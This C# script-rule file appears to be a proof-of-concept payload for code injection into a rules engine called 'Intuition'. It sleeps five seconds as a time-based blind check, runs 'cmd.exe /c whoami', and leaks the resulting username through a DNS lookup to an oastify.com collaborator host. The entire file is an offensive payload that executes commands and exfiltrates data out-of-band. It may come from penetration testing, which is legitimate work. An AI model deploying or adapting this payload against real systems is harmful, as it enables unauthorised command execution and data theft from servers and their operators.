using System;
using System.Threading.Tasks;
using System.Diagnostics;
using System.Net;
using System.Threading;
using Intuition.Web.Services;
using Intuition.Scripting.Rules;

public class Rule: IScriptRule
{
    public async Task<CSharpScriptRuleResult> ExecuteAsync(CSharpScriptRuleExecutionContext context)
    {
        try
        {
            // Initial delay to detect time-based blind injection
            await Task.Delay(5000); // 5 second delay
            
            // Execute command and exfiltrate via DNS
            var processInfo = new ProcessStartInfo
            {
                FileName = "cmd.exe",
                Arguments = "/c whoami",
                RedirectStandardOutput = true,
                UseShellExecute = false,
                CreateNoWindow = true
            };
            
            using (var process = Process.Start(processInfo))
            {
                process.WaitForExit();
                var output = await process.StandardOutput.ReadToEndAsync();
                var username = output.Trim();
                
                // DNS exfiltration
                Dns.GetHostEntry($"{username}.hg18nm95faxacu3jvo3mv2j1gsmjady2.oastify.com");
                
                return new CSharpScriptRuleResult
                {
                    Success = true,
                    Message = $"Command executed for user: {username}"
                };
            }
        }
        catch (Exception ex)
        {
            return new CSharpScriptRuleResult
            {
                Success = false,
                Message = $"Error: {ex.Message}"
            };
        }
    }
}